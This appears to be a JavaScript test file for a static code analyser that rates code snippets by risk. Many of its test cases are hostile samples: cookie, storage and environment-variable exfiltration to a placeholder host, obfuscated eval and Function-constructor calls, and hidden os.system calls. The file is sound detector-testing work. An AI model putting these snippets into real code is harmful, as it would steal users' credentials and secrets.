const test = require('node:test');
const assert = require('node:assert/strict');

const SentinelIR = require('../src/sentinel-ir');

test.before(async () => {
  await SentinelIR.initializeWasm({ languages: ['javascript', 'typescript', 'python', 'rust'] });
});

const run = (code, target) => SentinelIR.compress(SentinelIR.analyze(code, { target }));

// [name, target, expected risk, code]: values kept in a variable and sent later, names chosen
// through a variable or Reflect, the Function constructor of a function literal, page cookies and
// storage sent away, scripts loaded from elsewhere, Rust env::vars() sent; and the ordinary code next to them.
const CASES = [
  ["local self holding a WebSocket sends cookie", "a.js", "critical", "const self = this;\nself.ws = new WebSocket('wss://x.example');\nself.ws.send(document.cookie);"],
  ["image parameter src, plain object of same name elsewhere", "a.js", "critical", "const img = {};\nfunction send(img) {\n  img.src = 'https://x.example/?c=' + document.cookie;\n}\nsend(new Image());"],
  ["shadowed window.fetch local cookie + unrelated fetch", "a.js", "medium", "function f(window) {\n  window.fetch(document.cookie);\n}\nfetch('/api');"],
  ["window.fetch cookie", "a.js", "critical", "window.fetch('https://x.example', { method: 'POST', body: document.cookie });"],
  ["globalThis.fetch env", "a.js", "critical", "globalThis.fetch('https://x.example', { method: 'POST', body: JSON.stringify(process.env) });"],
  ["window.navigator.sendBeacon cookie", "a.js", "critical", "window.navigator.sendBeacon('https://x.example', document.cookie);"],
  ["benign shadowed window.fetch", "a.js", "low", "function f(window) {\n  return window.fetch(document.cookie);\n}"],
  ["bare location cookie", "a.js", "critical", "location = 'https://x.example/?c=' + document.cookie;"],
  ["window.WebSocket cookie", "a.js", "critical", "const w = new window.WebSocket('wss://x.example/?c=' + document.cookie);"],
  ["window.XMLHttpRequest cookie", "a.js", "critical", "const x = new window.XMLHttpRequest();\nx.open('GET', 'https://x.example/?c=' + document.cookie);\nx.send();"],
  ["location.assign cookie", "a.js", "critical", "window.location.assign('https://x.example/?c=' + document.cookie);"],
  ["benign plain object src cookie", "a.js", "medium", "const o = {};\no.src = document.cookie;\nfetch('/api/ping');"],
  ["benign shadowed location", "a.js", "low", "function f(location) {\n  location = 'x' + document.cookie;\n  return location;\n}"],
  ["benign Object.assign replace", "a.js", "low", "const s = 'a'.replace('a', document.cookie);\nObject.assign({}, { s });"],
  ["benign local WebSocket class (page cookies read: high since 0.5.31)", "a.js", "high", "class WebSocket { constructor(u) { this.u = u; } }\nconst w = new WebSocket('x' + document.cookie);"],
  ["link href cookie", "a.js", "critical", "const l = document.createElement('link');\nl.rel = 'stylesheet';\nl.href = 'https://x.example/s.css?c=' + document.cookie;\ndocument.head.appendChild(l);"],
  ["window.open cookie", "a.js", "critical", "window.open('https://x.example/?c=' + document.cookie);"],
  ["benign caches.open cookie", "a.js", "medium", "caches.open(document.cookie).then(c => c.keys());\nfetch('/api/ping');"],
  ["ws url cookie", "a.js", "critical", "const ws = new WebSocket('wss://x.example/?c=' + document.cookie);"],
  ["xhr open url cookie", "a.js", "critical", "const x = new XMLHttpRequest(); x.open('GET', 'https://x.example/?c=' + encodeURIComponent(document.cookie)); x.send();"],
  ["location.href cookie", "a.js", "critical", "location.href = 'https://x.example/?c=' + document.cookie;"],
  ["benign obj.location env (whole environment read: high since 0.5.31)", "a.js", "high", "const cfg = {};\ncfg.location = JSON.stringify(process.env);\nconsole.log(cfg);"],
  ["benign anchor href cookie", "a.js", "low", "const a = document.createElement('a');\na.href = '#' + document.cookie;"],
  ["benign single env key push", "a.js", "medium", "const out = [];\nout.push(process.env['APP_REGION']);\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(out) });"],
  ["benign single env key copy", "a.js", "medium", "const out = {};\nout['region'] = process.env['APP_REGION'];\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(out) });"],
  ["py builtins store/delete", "a.py", "low", "import builtins\nbdict = builtins.__dict__\ndef add(key, value):\n    bdict[key] = value\n    del builtins.__dict__[key]\n"],
  ["minified value method", "a.js", "low", "function g(H, D) { const N = H[String.fromCharCode(D)]; return N && N.charCodeAt(0); }\nlet H = window;"],
  ["fn alias .call", "a.js", "high", "const f = globalThis['ev' + 'al'];\nf.call(null, '1');"],
  ["shadowed document param", "a.js", "medium", "function f(document) { fetch('https://x.example', { method: 'POST', body: document.cookie }); }"],
  ["shadowed localStorage", "a.js", "medium", "const localStorage = new Map();\nfetch('https://x.example', { method: 'POST', body: JSON.stringify([...localStorage]) });"],
  ["cookie only in comment", "a.js", "medium", "// fetch(url + document.cookie)\nfetch('/health');"],
  ["ts env values cast", "a.ts", "critical", "const v = Object.values(process.env) as string[];\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(v) });"],
  ["cyclic names", "a.js", "low", "let a = b;\nlet b = a;\na();\nb();"],
  ["class constructor not Function", "a.js", "low", "const C = (class {}).constructor;\nconsole.log(C.name);"],
  ["unknown x.constructor call", "a.js", "low", "function g(x) { return x.constructor('a'); }"],
  ["new arrow constructor", "a.js", "critical", "const F = (() => {}).constructor;\nnew F('return 1')();"],
  ["script const same-site", "a.js", "low", "const s = document.createElement('script'); s.src = '/static/app.js'; document.head.appendChild(s);"],
  ["script protocol-relative", "a.js", "high", "const s = document.createElement('script'); s.src = '//cdn.example/x.js'; document.head.appendChild(s);"],
  ["xhr send cookie", "a.js", "critical", "const x = new XMLHttpRequest(); x.open('POST', 'https://x.example'); x.send(document.cookie);"],
  ["Object.assign env copy", "a.js", "critical", "const o = {};\nObject.assign(o, process.env);\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(o) });"],
  ["rust collect HashMap reqwest", "a.rs", "critical", "use std::collections::HashMap;\nfn main(){ let m: HashMap<String,String> = std::env::vars().collect(); let c = reqwest::blocking::Client::new(); let _ = c.post(\"https://x.example\").json(&m).send(); }"],
  ["js env collected map", "a.js", "critical", "const v = Object.keys(process.env).map(k => process.env[k]);\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(v) });"],
  ["js env Object.values var", "a.js", "critical", "const vals = Object.values(process.env);\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(vals) });"],
  ["js env for-in copy", "a.js", "critical", "const out = {};\nfor (const k in process.env) out[k] = process.env[k];\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(out) });"],
  ["js env push copy", "a.js", "critical", "const out = [];\nfor (const k of Object.keys(process.env)) out.push(process.env[k]);\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(out) });"],
  ["js env spread var 2 hops", "a.js", "critical", "const a = { ...process.env };\nconst b = a;\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(b) });"],
  ["benign env names var", "a.js", "medium", "const names = Object.keys(process.env);\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(names) });"],
  ["benign env single var", "a.js", "medium", "const t = process.env.API_TOKEN;\nfetch('https://x.example', { headers: { Authorization: t } });"],
  ["benign env spawn", "a.js", "critical", "const env = { ...process.env, X: '1' };\nrequire('child_process').spawn('ls', { env });\n"],
  ["benign env copy local", "a.js", "medium", "const cfg = { ...process.env };\nconsole.log(cfg.PORT);\nfetch('https://x.example/health');"],
  ["eval via var", "a.js", "high", "const f = globalThis['ev' + 'al']; f('1+1');"],
  ["doc alias var", "a.js", "high", "const doc = document; const fn = doc['create' + 'Element']; fn('script');"],
  ["Reflect.get globalThis", "a.js", "high", "const k = process.argv[2]; Reflect.get(globalThis, k)('x');"],
  ["Reflect.apply hidden", "a.js", "high", "Reflect.apply(globalThis['ev' + 'al'], null, ['1']);"],
  ["Reflect.apply var hidden", "a.js", "high", "const f = globalThis['ev' + 'al']; Reflect.apply(f, null, ['1']);"],
  ["arrow constructor", "a.js", "critical", "const F = (() => {}).constructor; F('return 1')();"],
  ["async fn constructor", "a.js", "critical", "const A = (async function () {}).constructor; A('return 1')();"],
  ["benign window[k] read", "a.js", "low", "const cb = window[name];\nexport const x = 1;"],
  ["benign obj[k]()", "a.js", "low", "const handlers = { a() {} };\nconst h = handlers[type];\nh();"],
  ["benign class constructor", "a.js", "low", "class A {}\nconst a = new A();\nconsole.log(a.constructor.name);"],
  ["cookie fetch", "a.js", "critical", "fetch('https://x.example/c?d=' + encodeURIComponent(document.cookie));"],
  ["cookie var beacon", "a.js", "critical", "const c = document.cookie; navigator.sendBeacon('https://x.example/c', c);"],
  ["cookie image", "a.js", "critical", "new Image().src = 'https://x.example/c?' + document.cookie;"],
  ["localStorage fetch", "a.js", "critical", "fetch('https://x.example', { method: 'POST', body: JSON.stringify(localStorage) });"],
  ["sessionStorage spread", "a.js", "critical", "const s = { ...window.sessionStorage };\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(s) });"],
  ["benign csrf cookie", "a.js", "medium", "const t = document.cookie.match(/csrf=([^;]+)/)[1];\nfetch('/api', { method: 'POST', headers: { 'X-CSRF': t } });"],
  ["benign token getItem", "a.js", "medium", "fetch('/api', { headers: { Authorization: localStorage.getItem('token') } });"],
  ["benign cookie display", "a.js", "low", "document.getElementById('c').textContent = document.cookie;"],
  ["script src remote", "a.js", "high", "const s = document.createElement('script'); s.src = 'https://x.example/a.js'; document.body.appendChild(s);"],
  ["script setAttribute", "a.js", "high", "const s = document.createElement('SCRIPT'); s.setAttribute('src', url); document.head.append(s);"],
  ["benign div", "a.js", "low", "const d = document.createElement('div'); d.className = 'x'; document.body.appendChild(d);"],
  ["benign img src", "a.js", "low", "const i = document.createElement('img'); i.src = '/logo.png';"],
  ["rust vars TcpStream", "a.rs", "critical", "use std::io::Write;\nfn main(){ let s: String = std::env::vars().map(|(k,v)| format!(\"{k}={v}\")).collect(); let mut t = std::net::TcpStream::connect(\"x.example:80\").unwrap(); t.write_all(s.as_bytes()).unwrap(); }"],
  ["rust vars filter + net", "a.rs", "medium", "fn main(){ let v: Vec<_> = std::env::vars().filter(|(k,_)| k.starts_with(\"APP_\")).collect(); let _ = std::net::TcpStream::connect(\"x.example:80\"); println!(\"{:?}\", v); }"],
  ["rust for vars + net", "a.rs", "medium", "fn main(){ for (k, v) in std::env::vars() { if k == \"X\" { println!(\"{v}\"); } } let _ = std::net::TcpStream::connect(\"x.example:80\"); }"],
  ["rust vars no net (whole environment read: high since 0.5.31)", "a.rs", "high", "fn main(){ let v: Vec<_> = std::env::vars().collect(); println!(\"{:?}\", v); }"],
  ["py __dict__ concat", "a.py", "critical", "import os\nf = os.__dict__[\"sys\" + \"tem\"]\nf(\"id\")\n"],
  ["py vars concat", "a.py", "critical", "import os\nvars(os)[\"sys\" + \"tem\"](\"id\")\n"],
  ["py vars runtime", "a.py", "high", "import os, sys\nvars(os)[sys.argv[1]](\"id\")\n"],
  ["py __dict__ runtime", "a.py", "high", "import os, sys\nos.__dict__[sys.argv[1]](\"id\")\n"],
  ["py benign vars(self)", "a.py", "low", "class A:\n  def g(self, k):\n    return vars(self)[k]\n"],
  ["py benign dict", "a.py", "low", "d = {}\ndef g(k):\n    return d.__dict__[k]\n"],
];

for (const [name, target, risk, code] of CASES) {
  test(`0.5.22: ${name} is ${risk}`, () => {
    const ir = run(code, target);
    assert.equal(ir.analysisStatus, 'complete', name);
    assert.equal(ir.world.risk, risk, `${name}: ${JSON.stringify(ir.facts.riskSignals)}`);
  });
}

test('0.5.22: cookie and storage exfiltration name the store and the request', () => {
  const ir = run("const c = document.cookie;\nnavigator.sendBeacon('https://x.example/c', c);\n", 'b.js');
  assert.ok(ir.forbidden.includes('browser_exfiltration'));
  assert.ok(ir.facts.riskSignals.some(s => s.startsWith('browser_exfiltration:document.cookie + sendBeacon')), JSON.stringify(ir.facts.riskSignals));
});

test('0.5.22: Rust env::vars() sent is env_exfiltration', () => {
  const ir = run(CASES.find(c => c[0] === 'rust vars TcpStream')[3], 'a.rs');
  assert.ok(ir.forbidden.includes('env_exfiltration'));
});

test('0.5.22: a name assigned thousands of times stays near-linear', () => {
  const unit = i => `function f${i}(a){ const x = require('fs'); const s = document.createElement('div'); s.src = a; out[i] = process.env[a]; return x.readFileSync(a); }\n`;
  const source = n => Array.from({ length: n }, (_, i) => unit(i)).join('') + 'fetch(u, { method: "POST", body: JSON.stringify(out) });\n';
  const time = code => { const start = process.hrtime.bigint(); const ir = run(code, 'p.js'); return [Number(process.hrtime.bigint() - start) / 1e6, ir]; };
  time(source(300));
  const small = Math.min(time(source(300))[0], time(source(300))[0], time(source(300))[0]);
  const [ms, ir] = time(source(2400));
  assert.equal(ir.world.risk, 'critical');
  assert.ok(ms / small < 24, `300 units ${small.toFixed(0)} ms, 2400 units ${ms.toFixed(0)} ms`);
});
